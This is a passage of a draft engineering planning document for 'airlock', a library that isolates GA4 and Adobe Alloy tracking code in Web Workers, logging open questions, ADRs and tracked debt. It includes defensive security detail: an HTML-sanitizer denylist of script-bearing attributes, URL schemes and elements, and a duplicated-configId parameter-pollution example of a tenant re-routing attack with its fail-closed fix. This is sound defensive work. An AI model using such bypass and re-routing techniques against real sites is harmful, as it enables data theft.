> Status: Draft (wizard-generated)
>
> Decisions the initial setup explicitly deferred. Each item has a resolution trigger.
> Resolve by writing an ADR and linking it here.

# Refinement Todo: airlock

> **Routing update (2026-10-06, [ADR-0038](decisions/adr-0038-reframe-onto-adobe-first-compatibility.md)):**
> Adobe compatibility is the next v1.0 gate; investigate access and the SDK surface in
> [R-014](research/R-014-adobe-first-compatibility.md). Existing MVP9/Meta/Ads/Floodlight residuals below
> remain unclosed and route to [vendor assurance](releases/vendor-parity-assurance.md).
> Per-capability input control, revocation and retention route to
> [granular policy](releases/granular-chamber-policy.md), with Adobe-critical dependencies pulled forward.
> SDK version/support, identity/login/logout, unload/offline/crash behavior, authoring/reporting and
> API-versus-UI setup are explicit investigation questions, not assumed capabilities.

## Architecture — design open questions (OQ1–OQ8)

**Adobe assurance update — 2026-10-12:** [ADR-0039](decisions/adr-0039-airlock-boundary-acceptance.md)
requires actual governed SDK wire, response/results and safe rendering. Further downstream
Adobe reporting/attribution is a nonblocking [follow-up goal](releases/adobe-reporting-follow-up.md)
owned by 056; trigger it for a concrete adopter need or suspected request discrepancy.
This changes no third-party residual, privacy/confinement rule or frozen-core decision below.

> Promoted 2026-08-25 from `architecture.md` § Open questions (finding #1 of the `/jig:analyze` pass). **MVP1 blockers** must be resolved — via `/jig:arch-review` then `/jig:adr-workflow new` — before SPIDR-splitting the risk-retirement spike. Leanings are recorded so reviewers have a position to attack.

### ~~OQ1 — Chamber isolation strength for MVP1 — ⛔ MVP1 blocker~~ — RESOLVED 2026-08-25
~~**Deferred:** Plain Web Worker vs QuickJS-compiled-to-WASM with a capability bridge. *Leaning: plain Worker for MVP1* — the GA4 connector is first-party code with no untrusted vendor JS; hard chamber isolation becomes load-bearing only at MVP2 (running alloy).~~
**Resolution trigger:** Before the risk-retirement spike spec. Record via ADR; let `/jig:arch-review` attack the leaning.
**Resolved by:** [ADR-0001: Chamber isolation strength for MVP1](decisions/adr-0001-chamber-isolation-strength.md).

### ~~OQ2 — Event descriptor shape + cycle semantics — ⛔ MVP1 blocker~~ — RESOLVED 2026-08-25
~~**Deferred:** Exact fields crossing the airlock, ordering guarantees, batching cadence, backpressure. This is the first architecture spec. (Failure-mode edges partly settled: keepalive-cap overflow splits into multiple cycles — architecture.md § Clarifications Q3.)~~
**Resolution trigger:** First architecture spec. Record via ADR before implementation.
**Resolved by:** [ADR-0002: Event descriptor shape and cycle semantics](decisions/adr-0002-event-descriptor-cycle-semantics.md).

### OQ3 — Vendor-neutral schema now vs emergent
**Deferred:** Commit to a Snowplow/Segment-style self-describing schema up front, or let it emerge from the GA4 mapping and generalize after MVP2? *Leaning: minimal/emergent* — avoid designing a schema before connectors validate it. (product-vision § Stack reconciled to this leaning, 2026-08-25.)
**Resolution trigger:** After MVP2 exercises the second connector archetype, or when a second wire-protocol connector needs shared event shapes.

### ~~OQ4 — Projection snapshot privacy boundary — ⛔ MVP1 blocker~~ — RESOLVED 2026-08-25
~~**Deferred:** Exactly what projection state is allowed to cross the airlock to the worker per event. Part of the boundary contract.~~
**Resolution trigger:** Before the risk-retirement spike spec; pin via `/jig:contracts` (capability API surface) and an ADR.
**Resolved by:** [ADR-0003: Projection snapshot read boundary](decisions/adr-0003-projection-snapshot-privacy.md).

### OQ5 — Identity / first-party cookie store home
**Deferred:** A no-go for MVP1, but where it eventually lives (orchestrator, main thread) and how connectors get scoped access.
**Resolution trigger:** When identity resolution leaves the no-go list (post-MVP2).
**Still open, 2026-09-11 cross-reference:** main-thread, per-vendor identity machinery has accreted piecemeal since this was written (GA4 `client_id`/`_ga` sourcing — 004-03, 017-02, 035-01, 039-03 — and most recently 026-04's pixel `identityCache`/`setIdentity` for Meta advanced-matching, `core/airlock.js`). Each is a narrow, per-connector read/cache, not the GENERAL first-party cookie store this OQ asks about — that remains a deliberate vision no-go.

### ~~OQ6 — Flicker oracle design~~ — RESOLVED 2026-08-27
~~**Deferred:** Screenshot-diff between pre- and post-decoration paint vs a CLS-after-apply proxy. A servo oracle-component question; the proxy-gap here is why the PZN demo item stays jig-supervised. This is also where the before/after CWV scoreboard (the "punchline" use case) becomes a pinned measurement surface (analyze finding #7).~~
**Resolution trigger:** When designing the servo oracle components for the spike (drive-order step 8).
**Resolved by:** [ADR-0005: Servo oracle design: AND-gate, isolation routing, and flicker (OQ6)](decisions/adr-0005-oracle-design.md) (the flicker-oracle routing half). **Scoreboard-surface residual RESOLVED 2026-09-03 by [spec 029 — the before/after CWV scoreboard](specs/029-cwv-scoreboard/spec.md):** the punchline is now a first-class, reproducible, honestly-hedged output — `npm run cwv:scoreboard` emits the naive/deferred/worker triple (`docs/scoreboard.md`, the committed durable card in tolerance-band language) + the Lighthouse load-CWV arm + a grounded `PROFILE=realistic` load; advisory (ADR-0005), not gating. Deferred beyond MVP5: varied per-tracker cost + the real customer-stack load (creds-gated); the RUM subsume (separate spec).

### ~~OQ7 — Inspector scope in MVP1~~ — RESOLVED 2026-09-03 (spec 028)
~~**Deferred:** How much of the "why did this beacon fire / hold at the seal / get gated" panel ships in MVP1 vs later.~~
**Resolution trigger:** When the diagnostics/inspector surface is specced.
**Resolved by:** [spec 028 — enforcement inspector](specs/028-enforcement-inspector/spec.md) (MVP5 fixed core). Scope shipped: a **read-layer** over the existing 009-02 `onDiagnostic` stream — one shared collector on all three seams (028-01), per-beacon decision chains via a collector-unique `beaconId` (028-02), and a drop-in, local, XSS-safe dev **panel** (028-03). Grounded that the inspector is a read-layer (no new instrumentation), so it lands cheaply. Deliberately NOT in scope (deferred beyond MVP5): a hosted/remote trace backend + persisted historical traces (MVP5 no-go); correlating a beacon back to the originating `push()` event type (worker-stripped — beacon-keyed only); the `unpinned-declared-origin`/payload-governance strip-chain correlation.

### ~~OQ8 — Distribution channel~~ — RESOLVED 2026-09-04
~~**Deferred:** git subtree (matching aem-martech/aem-experimentation) vs npm for the EDS audience. (Repo/package slug settled: `airlockjs`.)~~
**Resolution trigger:** Before the first external release cut.
**Resolved by:** [ADR-0015: Distribution channel: git-subtree (EDS convention)](decisions/adr-0015-distribution-git-subtree.md).

### OQ9 — MVP2 chamber isolation model + synchronous-host-access mechanism (coupled)
**Deferred:** The per-connector isolation model for MVP2 (worker-per-chamber vs QuickJS/WASM sandbox) and the synchronous cookie/storage access mechanism it requires are one coupled decision. R-004 grounded sync-access feasibility only in the plain-Worker single-realm model (host globals by reference); both MVP2 models break that precondition — separate-thread caches cannot share a synchronous cookie view without SharedArrayBuffer + Atomics (AD-4-forbidden); a WASM sandbox must marshal each read, losing the unmodified-stock-bundle property. Also unresolved: out-of-band-write staleness (a credentialed fetch `Set-Cookie`, a second tab, or a main-thread write leaving the worker's synchronous view stale). The MVP1 single-connector case (GA4 `client_id`) is served by a simple per-worker sync-cache; the multi-chamber case is not grounded. Promoted from [ADR-0001](decisions/adr-0001-chamber-isolation-strength.md) (its exposed forward-commitment).
**Resolution trigger:** Before the step-5 capability contract freezes. Settle via a **model-agnostic** coherency probe (e.g. a two-worker proxy exercising concurrent and out-of-band cookie writes) that does not presuppose the deferred B-vs-C model; then record via ADR.
**Probe (spec 011-01, in-band axis, 2026-08-28):** the two-worker coherency rig measured the in-band case — under the MVP1 seed+async-write-back shim generalized to two chambers, the sync-caches diverge on a concurrent RMW into a reproducible **split-identity fault** (both chambers mint an ECID; the jar loses one), and **broker-push invalidation self-heals** it. Window-width ≠ correctness (the coherent broker-push control carried the *wider* staleness window). Per the spec this is a **B-specific discriminator** (single-thread models event-loop-serialize the reads), a real input to the deferred model choice, **not** a premise-threatening no-go. The out-of-band axis (011-02), the go/no-go, and the resolving ADR (011-03) remain open.
**Probe (spec 011-02, out-of-band axis, 2026-08-28):** extended the rig with out-of-band writers. Both positive JS sources (a foreign main-thread script, a second same-origin tab) drive the identity cookie stale; a foreign write under the seed+async shim is a **split-identity fault** (the chamber mints a duplicate), and **broker-push invalidation self-heals** it — a **go** on the out-of-band axis, **not** a stop-and-re-shape. Detection: `cookieStore` `change` did **not** fire for `document.cookie` writes in this Chromium (the listener was validated via `cookieStore.set()`), so both sources detect via the **`document.cookie`-polling fallback** — i.e. option B must **poll**, not rely on `change`. Network `Set-Cookie` is confirmed a **negative boundary** (both variants; header unreadable, R-006 F4); the server-side/CNAME `kndctr_*` `Set-Cookie` mode is out of scope. The go/no-go synthesis + resolving ADR are **011-03**.
**Resolved — coherency/sync-access axis ([ADR-0008](decisions/adr-0008-oq9-coherency-sync-access.md), 2026-08-29):** **GO** — the async concurrent-first-mint fault (two chambers both mint → split identity, model-independent) is retired by **broker-side async request coalescing** (the single-threaded broker holds the second concurrent mint; async, no SAB), **conditional** for the wrapped-SDK archetype (Alloy) on chamber-side vendor-`fetch` interception into the orchestrator's *existing* main-thread dispatch (ADR-0004) + XDM mint-recognition; wire-protocol connectors (GA4) already satisfy it. OQ9's "one coupled decision" premise is **amended**: the coherency axis is separable from the B-vs-C model choice. **Carried forward** (narrower, contract-freeze-constrained): the B-vs-C isolation model, Option-C read-semantics, the design of the wrapped-SDK interception+coalescing mechanism (the freeze-held gate), and the 011-01 synchronous-mint reconciliation (owner approval — issue #125). Converged through 7 ADR-0008 frame-critique rounds; the demonstration slice **011-04 was abandoned** (the deterministic rig can't measure a race the broker serializes away).
**Resolved — B-vs-C isolation axis ([ADR-0009](decisions/adr-0009-mvp2-isolation-option-b.md), 2026-08-29):** **Option B** (a dedicated Worker per chamber) for the MVP2 proof scope; Option C / WASM deferred. Ratified against the built chamber ([spec 012-01](specs/012-mvp2-alloy-chamber/slice-01-host-and-boot.md)): stock alloy runs unmodified in a classic Worker, egress-confined; the 012-01 frame-critique's driver is **egress-chokepoint completeness for untrusted code** (B is adequate *because* AC5 makes the mediated `fetch` the sole network surface, not because a Worker is inherently safe). **The wrapped-SDK interception mechanism is built** (012-01 AC4 — vendor-`fetch` intercepted into the orchestrator's main-thread dispatch + minting), retiring the freeze-held gate for the **single-chamber** case. **012-02 built + demonstrated the concurrent-chamber coalescing** (2026-08-29): two concurrent alloy chambers both first-minting are coalesced by the single-threaded broker to **one** ECID in both jars (in-flight-hold + late-suppression via a completed-mint association; sync-register-before-await invariant; no SAB), while coalescing-off reproduces the split-identity fault — deterministic in a real two-Worker chromium rig (`rig:alloy-coalescing`). ADR-0008's mechanism is thus **demonstrated end-to-end** (single + concurrent chambers), turning its analytical GO into a shown one. This **lifts the freeze _hold_** — but **not** the freeze itself: ADR-0008's kill-criterion still requires a creds-gated **live-Alloy** mint-recognition re-probe before the step-5 contract freeze. **Still carried forward:** Option-C read-semantics (deferred, Option-C only); the **creds-gated live-Alloy mint-recognition re-probe** before the freeze. (The 011-01 synchronous-mint reconciliation, issue #125, was applied 2026-08-29.)
**Resolved — live-Alloy mint-recognition re-probe, mint axis ([spec 013-01](specs/013-mvp3-live-alloy-reprobe/slice-01-edge-roundtrip.md), 2026-08-30):** **CONFIRMED against real Alloy.** One live `interact` to `adobedc.demdex.net` (maintainer test datastream; `rig/alloy-live-reprobe.mjs`, HTTP 200) shows the genuine unmodified-alloy request is recognized as an `ecid-first-mint` (request-side, re-confirmed) **and** the **real** Edge response's `identity:result`/ECID handle is extractable by the same `extractEcidFromInteractResponse` path (response-side — the new probe): ADR-0008's **mint-recognizability kill-criterion holds live**. The **contract-freeze mint axis is cleared** — **necessary, not sufficient**: the broader wrapped-SDK contract-freeze still awaits **013-02** (egress fan-out) + **013-03** (config-integrity). Durable **creds-free** regression landed: `test/fixtures/alloy-live-interact.redacted.json` (identifier VALUES redacted, SHAPE preserved) + `test/alloy-live-mint-recognizability.test.js`. AC3 (deterministic concurrent live coalescing) is **unconstructable** against un-gateable real Edge — correctness stands on 012-02's hermetic proof (method gap recorded, not hidden). The **host-seeded-identity fallback is NOT needed**. Real response also carried a live Target `personalization:decisions` (`__view__`) + `locationHint:result` cluster hints — live inputs 013-02/03 build on.
**Tracked debt — wrapped-SDK core integration + hardening (012-01 review, 2026-08-29):** (a) the round-trip egress (request/response, host-owned URL rewrite, cookie write-back) currently lives in the rig harness as a *parallel* mirror of `core/airlock.js` — wire it into `core/airlock.js` proper (**named owner needed**, so the harness isn't the sole home of an egress model core doesn't share — arch-review flag 1); (b) decide whether the wrapped-SDK **round-trip egress surface** is lifted into `contracts/*.d.ts` or stays chamber-internal gated by the seal (arch flag 2 — `handle → EgressRequest[]` models only fire-and-forget); (c) **converge the two connector-hosting paths** (generic `core/connector-host.js` vs GA4-hardcoded `core/chamber.worker.js`) — retrofit GA4 onto the host so they don't calcify (arch flag 3); (d) wrapped-SDK **production-hardening** (012-01 craft nits): confine the dead-man real-fetch guard, tighten the blanket `eslint-disable`, add a fetch-shim timeout so a never-answered main response can't hang `sendEvent`; (e) **the coalescing broker's in-flight hold reject path** — the rig broker now **settles held awaiters on first-mint dispatch failure** (012-02 craft fix: `catch` rejects held chambers with the error, `completed` left unpopulated → self-heal; tested with a bounded timeout so a regression hangs the test, not the suite); the **core port must preserve** this reject/failure path, and still consider a `completed`-association **invalidation-on-reset** path (bounded today by datastream cardinality, no leak).
**Resolved — (a) named owner + (b) contract home, single-chamber case ([spec 014-01](specs/014-mvp3-wrapped-sdk-core-integration/slice-01-roundtrip-egress-core.md), [ADR-0010](decisions/adr-0010-roundtrip-egress-capability.md), 2026-08-30):** (a) the round-trip egress now has a named owner in `core/` — **not** `core/airlock.js` itself (deliberately left untouched this slice, per the ADR/spec Assumptions; convergence is 014-03) but a **new sibling module**, [`core/wrapped-sdk-host.js`](../../core/wrapped-sdk-host.js), which owns the main-thread round-trip dispatch + cookie write-back reconciliation, extracted from the rig harness (`rig/alloy-chamber-harness.html`) and proven against the 012-01 single-chamber scenario running through `core/` (`rig/alloy-core-host.mjs`, `npm run rig:alloy-core` — PASS, all 26 assertions green). (b) the round-trip egress surface is **declared AND gated** (ADR-0010 Option A, not either/or): `caps.egress.dispatch(req) -> Response` is documented in [`contracts/capability.d.ts`](../../contracts/capability.d.ts) (additive; `EgressDispatchRequest`/`EgressDispatchResponse`, pinned in `test/contract-stability.test.js`) and routed through the orchestrator's own `dispatch` implementation — the single chokepoint a future MVP3 seal gates against the manifest's declared `endpoints`/`purposes` (gate-able, not yet gated — the seal is unbuilt). Partial progress on (d): the **fetch-shim timeout** hardening lands in `core/wrapped-sdk-host.js` (bounded-timeout unit test, `test/wrapped-sdk-host.test.js`), and the dead-man real-fetch guard stays confined (unchanged chamber, re-asserted by the rig `workerRealFetchCalls===0`) — but the blanket `eslint-disable` in `connectors/alloy/alloy-chamber.worker.js` is **untouched** (that file is read-only for this slice) and remains open. **(c) and the rest of (d)/(e) remain open** — carried to 014-02 (coalescing broker into `core/`) and 014-03 (GA4 retrofit onto the generic host / hosting-path convergence). **014-01 arch-review follow-ups (logged):** (arch-4, load-bearing for 014-03) the one-seam convergence must host `core/egress.js`'s **synchronous unload fast path** — an async `caps.egress.dispatch(req)→Promise` cannot serve it, and `EgressDispatchRequest` carries no `keepalive` (ADR-0004); (arch-2) `reconcileForBrokerJar` strips `Secure`/`SameSite` for the localhost rig — a **production https** host must **preserve** them (cookie-security downgrade otherwise) — **partly addressed (bug 010, owner decision A, 2026-12-12):** `reconcile` takes an optional second argument carrying only an allowlisted `SameSite` and `Secure`, written in a secure context (`Domain` still never honoured); (arch-3) `GrantedCapabilities` now mixes chamber-facing (`egress.dispatch`) + host-side (`cookies.reconcile`) capabilities — an honest split may be worth it in 014-03; (arch-5) `CapabilityRequest.egress:boolean` can't distinguish the two egress models (deferred to 014-03 by ADR-0010's open question).
**Resolved — (e) coalescing broker's reject-path carried into core ([spec 014-02](specs/014-mvp3-wrapped-sdk-core-integration/slice-02-coalescing-core.md), 2026-08-30):** the concurrent-chamber mint-coalescing broker (in-flight-mint table + completed-mint association) is ported into `core/` as a new sibling module, [`core/coalescing-broker.js`](../../core/coalescing-broker.js), sitting ABOVE 014-01's per-chamber round-trip dispatch as the single coalescing point shared across chambers (every chamber's `caps.egress.dispatch = (req) => broker.handleInterceptedFetch(req)`, one broker instance per shared-identity scope). **The reject-path (012-02's craft fix) is preserved EXACTLY**: a first-mint dispatch failure rejects every chamber held in-flight with the same error, `completed` stays unpopulated (self-heal) — tested with the same bounded-timeout pattern (`test/coalescing-broker-core.test.js`, ported from `test/alloy-coalescing-broker.test.js`) and demonstrated live in a real two-chamber-through-core chromium rig (`rig/alloy-coalescing-core.mjs`, `npm run rig:alloy-coalescing-core` — PASS, all 30 assertions green): AC1/AC3/AC4 run through two real core-hosted chambers sharing the one broker; the reject-path (AC2) is exercised directly through a dedicated broker instance (the held-awaiter code path a real chamber's intercepted-fetch dispatch hits 1:1), deliberately decoupled from alloy-SDK-internal error handling. **Still carried forward, unresolved:** the `completed`-association **invalidation-on-reset** path — still bounded today by datastream cardinality (no leak), but a chamber-reset flow that should re-mint is not yet modeled. **XDM mint-recognition relocated (arch-review [1] fix):** the broker is now **vendor-neutral** — `recognize`/`extractIdentity` are **injected**, not imported — and the alloy recognizer moved `rig/alloy-xdm-mint.js → connectors/alloy/xdm-mint.js` (10 importers repointed), so `core/` imports **nothing** from `rig/` (guarded by `test/core-boundary.test.js`). **014-03 follow-ups (arch-review):** (arch-2) retire/redirect the duplicate 012-02 rig broker (`rig/alloy-coalescing-broker.js` — its import was repointed so it still builds; two verbatim copies = drift hazard); (arch-3) the MVP3 **seal-binding point** — broker-entry (gates every mint pre-coalesce) vs real-egress (misses coalesced-away mints) — adjacent to 014-01's arch-4. **(c)** (converging the two connector-hosting paths) remains open, carried to 014-03.
**Resolved — (c) the two connector-hosting paths converged ([spec 014-03](specs/014-mvp3-wrapped-sdk-core-integration/slice-03-converge-hosting.md), 2026-08-30):** GA4 is retrofitted onto `core/connector-host.js` — the same mechanism alloy's chamber hosts through. A new [`connectors/ga4/connector.js`](../../connectors/ga4/connector.js) expresses GA4 as a `ConnectorFactory` (`createGa4Connector`: manifest -> init -> handle), authoring GA4's first manifest (`events`/`reads` declared as an explicit **wildcard** `["*"]` — GA4 accepts arbitrary custom event names and `mapToMp` forwards the whole `params` object, exactly the case ADR-0006 names: "a connector forwarding arbitrary developer params declares a wildcard"; `capabilities.cookies` + `purposes` per ADR-0006/0007). `handle` bridges the contract's `AirlockEvent` to `mapToMp`'s legacy `{type,params}` descriptor via `event.params || event.payload` — the SAME bridge alloy's `toXdm` already uses — and re-homes the per-tracker `busy(workFactor)` fan-out; `mapToMp` itself is **byte-identical** (`git diff connectors/ga4/map.js` empty). `core/chamber.worker.js` is **rewritten in place** (same filename — `build.mjs`/the rig probes/`adapters/eds/index.js` all hardcode the `./chamber.worker.js` sibling specifier, so keeping the name avoided a cascade of unrelated renames) to thin worker-side glue hosting `createConnectorHost(createGa4Connector, cfg)`, exactly mirroring `connectors/alloy/alloy-chamber.worker.js`'s shape — no exported pure function remains there (the old `mapBatch` export is retired; its Node-testability need is now served by `connectors/ga4/connector.js` + `core/connector-host.js`, both independently unit-tested — `test/ga4-connector.test.js`, ported `test/chamber-isolation.test.js`). **`core/airlock.js` needed ZERO changes** (a stronger outcome than the anticipated "Worker URL + init payload" edit): the new chamber consumes the exact same `{trackers, workFactor, endpoints, ctx}` init payload and lives at the exact same `./chamber.worker.js` specifier already in place, so `git diff core/airlock.js` is empty. Verified end-to-end against the REAL production build + a real browser Worker (`npm run build`, `npm run rig:e2e` — PASS; `npm run rig:isolation` — PASS), not just unit tests. **arch-2 rig-broker retirement (from 014-02, above) is ALSO resolved here, mechanically**: `test/alloy-coalescing-broker.test.js` + `rig/alloy-coalescing.mjs` + `rig/alloy-coalescing-harness.html` now import `core/coalescing-broker.js` (injecting the alloy recognizer from `connectors/alloy/xdm-mint.js`, exactly like `test/coalescing-broker-core.test.js`); `rig/alloy-coalescing-broker.js` is deleted — exactly one broker implementation remains.
**Tracked debt — 012-03 (DOM-injection capability + decisions, 2026-08-29 review):** (f) **`decisions.fetch` pull peer** is declared-but-not-built, disambiguated only by docstring (unlike `insertAfterInteraction`, which rejects loudly) — make its not-built status loud in the type, and pin it + `DomHandle` in `contract-stability.test.js`. (g) **`reserveSpace` "layout-stable by construction" is conditional** on the host sizing `minHeight >= decision height` — an over-tall fill reflows; add a production **overflow-clip** so the box can't grow (currently documented as the honest boundary). (h) **AC3c eager-phase wiring** — production must invoke `reserveSpace` in the EDS **eager pre-paint** phase (distinct from airlock's lazy boot); the rig proves the mechanism, not the production wiring. (i) **proposition-shape parsing is split** across `connectors/alloy/decisions.js` + `adapters/eds/decisions-exposure.js` (both re-narrow `Decision.content`) — extract a shared accessor. (j) **the DOM-injection capability touches the "orchestrator is the only DOM-writer" invariant** (`architecture.md`) more directly than cookie sourcing — weight when the adapter→`core/` migration (OQ13) is prioritized. (k) **SECURITY — the `reserveSpace` `fill` uses `innerHTML`** (by-design for authored Target offers, as alloy's own `renderDecisions:true` does): `innerHTML` won't run inserted `<script>` but `on*` handlers survive, so the trust boundary is "Target content trusted + Trusted-Types policy". Production must slot a **sanitizer** via the injectable `setContent` hook + rely on the EDS **TT** policy — do not host untrusted decision HTML without it.
**Resolved — (k) the active-markup sanitizer boundary ([spec 018-01](specs/018-reservespace-security/slice-01-sanitizer-boundary.md), 2026-08-30):** `reserveSpace().fill()`'s default `setContent` is now SANITIZE-then-write, not raw `innerHTML`. **Load-bearing correction made:** the EDS default Trusted-Types policy is COMPATIBILITY-only for the `Element innerHTML` sink (`probes/eds-testbed/scripts/scripts.js:61-78` — it does not strip `on*` or `<script>` there), so "rely on the EDS TT policy" was never a sanitization property — the sanitizer is airlock's OWN: a new vendor-neutral, import-free [`core/sanitize-html.js`](../../core/sanitize-html.js) (`sanitizeHtml(html, { parse })`, parser injected not imported) parses on an inert `DOMParser` and strips every `on*` attribute, `javascript:`/`vbscript:`/`data:text/html` values on the active URL attributes (`href`/`src`/`xlink:href`/`formaction`/`action`/`background`/`poster`), and the `script`/`iframe`/`object`/`embed`/`base`/`meta`/`link` elements — including recursing into a `<template>`'s separate `.content` fragment (a well-known sanitizer-bypass vector found and closed while building the rig, not in the original denylist text). The default write assigns the sanitized value through a memoized Trusted-Types policy (`adapters/eds/dom.js`) when available, else a plain-string fallback — the whole write stays in a try/catch (never breaks the page). The seam stays injectable (`opts.setContent` fully overrides, unchanged) — the default is conservative defense-in-depth, not a complete XSS guarantee (mutation-XSS / parser-differential bypasses, e.g. a `<noscript>` scripting-context mismatch, are named as an explicit, non-gated known boundary, not silently closed). **Proven in a real-chromium Playwright rig** (`rig/sanitize-boundary.mjs`, `npm run rig:sanitize`, wired as a GATING step in `.github/workflows/ci.yml`'s `browser-oracle` job) under the exact EDS boilerplate CSP — Node/vitest has no `DOMParser` and this project ships no jsdom, so the real parse→strip→serialize proof cannot run hermetically (`test/sanitize-html.test.js` covers only the pure predicates + DI wiring). mvp3.md's release-check security criterion is now met.
**Resolved — (f), (g), (i) the reserveSpace/decisions hardening nits ([spec 018-02](specs/018-reservespace-security/slice-02-hardening.md), 2026-08-30):** (f) the granted `decisions.fetch` pull peer — built only in `connectors/alloy/alloy-chamber.worker.js` (the sole site that constructs it) — now REJECTS with a "declared-not-built" message instead of silently resolving `[]` (ambiguous between "no decisions this cycle" and "not built"), mirroring `insertAfterInteraction` (`adapters/eds/dom.js`); `deliver` (the push channel alloy actually uses) is untouched, and a grep confirmed no caller relied on the old `[]` (only `granted.decisions.deliver` is consumed, `connectors/alloy/connector.js`). `contract-stability.test.js` gains a `DomHandle` shape pin (previously unguarded, incl. the optional `fill`) plus a source-text behavioral assertion that the granted `decisions.fetch` throws. (g) `reserveSpace` (`adapters/eds/dom.js`) now caps the reserved box at `minHeight` by default (`max-height` + `overflow: clip`, additive alongside the existing `min-height` reserve) — `min-height` alone is a FLOOR not a ceiling, so a taller fill used to grow the box and reflow surrounding content regardless of `overflow`; capping both makes "layout-stable by construction" true unconditionally, no longer contingent on host sizing discipline (the honest-boundary comment is updated accordingly). A new `ReserveSpaceSpec.grow?: boolean` (additive, pinned in `contract-stability.test.js`) opts a specific reserve OUT of the clip for a host that legitimately wants a growable box. (i) the two `Decision.content`-unwrap re-narrowings are **not** fully unified — a genuine rule-of-three EXCEPTION, not an oversight: `connectors/alloy/decisions.js` now exports a shared `contentOf(x)` base accessor (byte-identical to `htmlOfDecision`'s former inline ternary), and `adapters/eds/decisions-exposure.js`'s `propositionOf` imports + calls it but keeps its OWN extra scope/id-identity gate on top — kept for STRICT byte-identity with the pre-018-02 behavior (018-02 review correction: the two predicates AGREE on every contract shape — a Decision whose `content` lacks scope/id yields `null` both ways; they diverge ONLY on a non-contract chimera `{scope, id, content:{…no scope/id}}` that nothing in the airlock produces, so the difference is prose-only + untested), rather than fully unifying — forcing unification would change that latent non-contract case. Both existing suites (`alloy-decisions`/`decisions-exposure`) stay green UNCHANGED — only new pins/assertions were added. **Still open, unaffected by this slice:** (h) production must still invoke `reserveSpace` in the EDS eager pre-paint phase (distinct from airlock's lazy boot) — the rig proves the mechanism, not the production wiring; 018-02 hardens the existing mechanism, it does not add the wiring. **RESOLVED (2026-09-07 reconciliation, ADR-0018 / MVP6 close-out):** spec 033-03's `reservePersonalization` (`adapters/eds/reserve-personalization.js`) IS that synchronous eager pre-paint entrypoint — called from `loadEager` before `body:appear` and handed to `boot(config)` — so 018-h is de-facto closed; a factual reconciliation, not a new decision. (j) whether/when the DOM-injection capability migrates from `adapters/eds/` to `core/` (the "orchestrator is the only DOM-writer" invariant) remains an open weighting against the OQ13 adapter→core migration, not resolved here.
**MVP3 input — 012-04 (manifest declaration-shape + alloy characterization, 2026-08-29):** the alloy connector now carries a **declared, NOT enforced** `ConnectorManifest` — `endpoints` advisory (ADR-0006) + a `purposes` annotation (ADR-0007, added additively to [`contracts/connector.d.ts`](../../contracts/connector.d.ts)) — and the two-axis behaviour characterization is delivered ([spec 012-04 §Findings](specs/012-mvp2-alloy-chamber/slice-04-manifest-characterize.md)). **The inputs MVP3's secured-seam design consumes:** (a) the manifest `endpoints` is a **FLOOR** — the server-directed demdex/ID-sync egress breadth (Findings Axis 1, live-only) is **creds-gated** to MVP3's live-Alloy Risk-First probe before an endpoint ceiling can bite for the CDP (ADR-0006 kill-criterion); (b) default-context device/web collection (Axis 2) is **NOT chamber-observable by design** (the shimmed-away ambient globals) — MVP3 must ground it by R-004/Adobe docs or a real-DOM main-thread run, **not** a live-in-chamber run; (c) the declared `purposes` vector is what MVP3's ADR-0007 grant resolver reads — nothing gates on it yet (the seal is unbuilt), and a **boundary sentinel** ([`test/alloy-manifest-declaration.test.js`](../../test/alloy-manifest-declaration.test.js)) guards the declared-not-enforced boundary (it asserts an *absence* of gating and goes red the moment MVP3 enforcement is added).
**Measured — egress-breadth Axis-1 live ([spec 013-02](specs/013-mvp3-live-alloy-reprobe/slice-02-egress-fanout.md), 2026-08-30):** the **real-DOM main-thread reference run** (stock alloy, `renderDecisions:true`, real datastream; `rig/alloy-live-fanout.mjs`) fired **2 Adobe-first-party origins** — `adobedc.demdex.net` + `edge.adobedc.net`, both `fetch`/POST → **confined** (the real egress is **2** origins, not the stub's single host), roster-stable across two runs. **ZERO third-party (demdex ID-sync / AAM) fan-out** fired → recorded as a **LOWER BOUND**: this test org has no AAM third-party destinations, so the null result is a **test-org-config artifact, NOT evidence of narrow egress** — the endpoint-ceiling enforcement is **barred** from reading this count as ceiling cardinality. The `<img>`-pixel **shim-swallowed** risk (the no-DOM chamber silently drops DOM-pixel syncs) is **method-validated but unmeasured** here (no 3rd-party syncs to swallow). Verdict: **ADR-0006's "FLOOR not map" holds** for the CDP archetype; a **representative-AAM-destinations re-run** (production-org follow-up) is needed to measure the true 3rd-party breadth + an actual shim-swallow.
**Requirement — config-integrity / same-host tenant re-routing ([spec 013-03](specs/013-mvp3-live-alloy-reprobe/slice-03-config-integrity.md), 2026-08-30):** a compromised alloy chamber can re-point its **datastream** (alloy's `configId`) to an **attacker Adobe tenant on the SAME allowed host** (`adobedc.demdex.net`), sending the user's identity/analytics to the attacker while every host/endpoint allow-list check passes — the tenant rides *outside* the host/path the seal keys on (verified tenant-blind vs ADR-0004/0006). Config is **chamber-mutable** (the chamber owns the alloy instance — re-`configure` or a crafted bypass fetch), so host-owned-config-at-boot is **necessary-but-not-sufficient**. **Demonstrated mitigation (creds-free):** a **seam-side config-integrity check** at the main-thread dispatch ([`rig/config-integrity.js`](../../rig/config-integrity.js), `test/alloy-config-integrity.test.js`) that pins the outbound datastream to the host-set value and **holds at the seal on mismatch** — catches the re-route even from a chamber that owns alloy. **ADR-0006 gap:** its endpoint ceiling does not cover same-host tenant re-routing — file a **config-integrity addition**. **Design lessons (013-03 craft review — must reach the ADR-0006 addition):** (1) **re-derive / OVERRIDE**, not parse-and-compare — a check that trusts the hostile chamber's own URL is evadable (parameter pollution `?configId=<honest>&configId=<attacker>` slips past `.get()`); the seam must re-derive the dispatch URL with only the host pin (`pinnedDispatchUrl`); (2) **fail CLOSED** — absent / duplicated / mismatched configId all HOLD (`getAll`); (3) **bind at BOTH egress seams** (worker `mapBatch` + unload fast path, OQ16); (4) the **orgId/body co-vector** is a residual (datastream-pinning controls routing; close orgId via read-minimization / body inspection if routing-relevant). **AC1 CONFIRMED live (2026-08-30):** real Edge accepts a re-pointed *valid* datastream on the byte-identical host (honest + attacker → HTTP 200, garbage configId → HTTP 400 ⇒ Edge routes by tenant; the host allow-list is blind); the seam-side check holds it (`rig/alloy-live-reroute.mjs`). The threat is now demonstrated end-to-end, not just by inspection. **Remaining follow-up:** ~~wire the seam check into `core/` (MVP3 enforcement)~~ **— being resolved by [spec 015-01](specs/015-mvp3-config-integrity-enforcement/slice-01-fail-closed-enforcement.md) + [ADR-0011](decisions/adr-0011-config-integrity-enforcement.md)** (generic host+tenant control in `core/`, fail-closed hold, 009-02 alert). **Open residual — 